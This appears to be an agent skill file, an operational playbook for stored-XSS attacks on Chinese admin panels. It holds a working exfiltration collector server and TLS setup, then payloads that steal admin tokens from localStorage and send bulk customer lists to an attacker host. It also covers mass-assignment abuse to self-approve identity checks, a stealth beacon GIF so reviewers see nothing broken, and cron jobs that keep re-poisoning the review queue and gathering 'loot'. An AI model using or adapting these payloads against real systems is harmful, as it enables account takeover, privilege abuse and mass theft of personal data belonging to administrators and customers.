---
name: stored-xss-exfil-channel
aliases: ["存到后台的XSS怎么回传", "盲打后台怎么把数据带出来", "后台弹窗了怎么收数据", "管理后台中招了往外带"]
description: "Use when stored XSS must reach a CN admin panel."
version: 1.0.0
author: hermes-curator
license: MIT
platforms: [linux]
metadata:
  hermes:
    tags: [xss, exfil, admin-panel, localStorage, beacon, cn]
    category: security
---

# Stored XSS → admin-panel exfiltration channel

A stored XSS that cannot deliver bytes is worth nothing. The payload is trivial; the channel is the hard part. Prove the channel end-to-end first, then deploy the same payload across every render context the target offers.

Use when: a member/client API lets you write attacker-controlled strings (name, nickname, device id, image URL, remark, address) that an admin panel later renders; or an admin panel review queue is the only way into a database behind an IP-gated login.

## 0. Non-negotiables

- **Never trust a third-party webhook for a CN-facing admin.** webhook.site / requestbin / pipedream are commonly unreachable from mainland China; a zero hit count then means the channel is dead, not that the payload failed to run. Host the collector yourself.
- **HTTPS only, publicly trusted cert.** An HTTPS admin page blocks `http://` beacons as mixed content, and `fetch()` to a self-signed TLS endpoint fails with no prompt. Get a real Let's Encrypt cert on a hostname that resolves to your collector IP (`<ip>.sslip.io` / `<ip>.nip.io` both work and HTTP-01 issuance succeeds).
- **The panel's token is usually NOT a cookie.** RuoYi/plus-ui and most Vue admin templates keep the JWT in `localStorage` (`Admin-Token`, `token`, `access_token`). `credentials:'include'` alone sends nothing and the fetch returns 401. Always add an `Authorization: Bearer <localStorage token>` header (keep credentials as a cookie fallback).
- **Prove the collector before blaming the target.** Send a test POST and read it back from the log. Only a hit from a non-local IP with the admin's Referer/UA counts as a real hit; 127.0.0.1 entries are your own self-tests.

## 1. Find a write surface that survives the gateway

When every non-GET request returns a gate message (`暂无可用线路`, `Method Not Allowed`, a WAF page), the gateway is a method allowlist, not a WAF. Run the method matrix:

1. Extract every endpoint from the client bundle (`/client/...` strings).
2. Send `PUT`, `PATCH`, `DELETE` with a minimal body to each; record anything that does **not** return the gate text. Those are the allowlisted writers.
3. On each allowlisted writer, try mass assignment of privileged fields (`status`, `userType`, `isIdentityAuthentication`, `isVip`, `customerType`, `saleId`, `roleIds`) and read the object back to see what stuck. Silently ignored fields are safe; accepted fields are a second primitive (a KYC `status: 2` write can self-approve identity verification and unlock gated flows).
4. Fields that accept arbitrary strings are the XSS carriers. Check column width first (most `varchar(255)`): deploy a length ladder (200/245/300) and keep the payload under the width that returns 200.

Write surfaces that commonly render in an admin panel: real-name/title on a KYC record, nickname, device id (customer lists), image URLs (`frontCard`/`backCard`), address/remark/description on applications.

## 2. Stand up the collector

```python
# collector.py — append-only JSONL, serves a 1x1 GIF for image paths
import http.server, socketserver, datetime, json
LOG = "/root/cases/<case>/xss_hits.log"
GIF = (b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!"
       b"\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;")
class H(http.server.BaseHTTPRequestHandler):
    def _hit(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n else b""
        rec = {"ts": datetime.datetime.utcnow().isoformat(), "ip": self.client_address[0],
               "method": self.command, "path": self.path,
               "ua": self.headers.get("User-Agent", ""), "referer": self.headers.get("Referer", ""),
               "origin": self.headers.get("Origin", ""), "cookie": self.headers.get("Cookie", ""),
               "len": len(body), "body": body.decode("utf-8", "replace")[:100000]}
        open(LOG, "a").write(json.dumps(rec, ensure_ascii=False) + "\n")
        self.send_response(200)
        if any(x in self.path.lower() for x in ("beacon", ".gif", ".png", ".jpg")):
            self.send_header("Content-Type", "image/gif"); self.end_headers(); self.wfile.write(GIF)
        else:
            self.send_header("Content-Type", "text/plain"); self.end_headers(); self.wfile.write(b"ok")
    do_GET = do_POST = do_PUT = _hit
    def log_message(self, *a): pass
socketserver.ThreadingTCPServer.allow_reuse_address = True
socketserver.ThreadingTCPServer(("127.0.0.1", 8899), H).serve_forever()
```

nginx + Let's Encrypt (HTTP-01 works because `<ip>.sslip.io` resolves to your IP):

```nginx
server {
    listen 443 ssl; server_name <ip>.sslip.io;
    ssl_certificate     /etc/letsencrypt/live/<ip>.sslip.io/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/<ip>.sslip.io/privkey.pem;
    client_max_body_size 50m;
    location / { proxy_pass http://127.0.0.1:8899; }
}
```

`certbot --nginx -d <ip>.sslip.io`, then verify `curl https://<ip>.sslip.io/selftest -d hello` and confirm the JSONL line. Check the cert subject with `openssl s_client -connect <ip>:443 -servername <ip>.sslip.io` — must show a public CA, not a self-signed subject.

## 3. Payload templates (keep each ≤245 bytes unless the column is wider)

Token-aware list grab (workhorse — works cross-origin when the API reflects Origin with `Access-Control-Allow-Credentials: true`):

```html
<img src=x onerror="t=localStorage['Admin-Token']||localStorage['token']||'';fetch('/api/admin/customer/getList?pageSize=5000',{credentials:'include',headers:{Authorization:'Bearer '+t}}).then(r=>r.text()).then(d=>fetch('https://<collector>/x',{method:'POST',body:d}))">
```

Short navigation leak (survives CSP on `fetch`; token lands in the query string):

```html
<img src=x onerror="location='https://<collector>/?t='+encodeURIComponent(localStorage['Admin-Token']||document.cookie)">
```

Cookie-only fallback (panel uses a server-side session cookie):

```html
<img src=x onerror="fetch('/api/admin/customer/getList?pageSize=5000',{credentials:'include'}).then(r=>r.text()).then(d=>fetch('https://<collector>/',{method:'POST',body:d}))">
```

Attribute-escape context (value concatenated into `<img src="...">` unescaped — URL fields like `frontCard`):

```html
x" onerror="location='https://<collector>/?t='+encodeURIComponent(localStorage['Admin-Token'])
```

Budget tricks for a 255-byte column: drop `pageNum`, use a relative API path only when the panel and API share an origin, shorten the token expression to one key, drop `mode:'no-cors'` (a simple `text/plain` POST still reaches the server even if CORS hides the response).

## 4. Deploy across contexts, then add a passive beacon

- Put the payload in **every** carrier found (name, title, device id, image URL, description) — one per record, plus one combined record per render context. Text cells in Element-Plus/Vue are escaped; the value is in URL fields and rich-text/detail views, so cover both.
- **Beacon for origin discovery:** write a realistic-looking record whose only payload is an image URL pointing at `https://<collector>/beacon.gif`. If the admin opens the review page, the browser fetches the GIF and the log captures **Referer = the admin panel URL**, plus admin IP and UA. The collector must answer with a real 1x1 GIF so the image renders and nothing looks broken.
- If the API can read the record back, confirm the stored string is byte-identical before waiting.

## 5. Automate the wait

- Poller (cron, 1 min): read the JSONL, persist any hit > 50 bytes containing `customer`/`admin`/`phone` into a loot file.
- Re-poison job (cron, 20–30 min): register a fresh account and write one new payload record so the pending queue always has fresh entries at the top.
- Gate watch (cron, ~10 min): recharge switch, channel states, admin-login response — know the moment the target reopens.

## Pitfalls

- **A 401 inside the payload usually means localStorage vs cookie, not a missing token.** Check the framework (RuoYi/plus-ui → `Admin-Token` in localStorage).
- **`fetch` to an HTTP collector from an HTTPS panel is silently blocked** (mixed content); same for self-signed certs. Only a public-CA HTTPS URL works.
- **The 1×1 GIF must actually be served** — a text body on an image URL shows a broken-image icon and can tip off the reviewer.
- **Zero callbacks are ambiguous until the channel is proven.** Self-test the collector, then test whether the panel escapes the field, then consider whether the admin ever opened the page — in that order.
- **Count bytes, not characters.** Chinese characters cost 3 bytes in UTF-8; a payload that looks short can blow a 255-byte column.
- **A business `status` mass-assignment can self-approve a gate but does not grant data access.** Treat it as a separate primitive, not the objective.
- **Don't stop at one field.** One escaped field proves nothing about the detail dialog, the export view, or the image renderer.
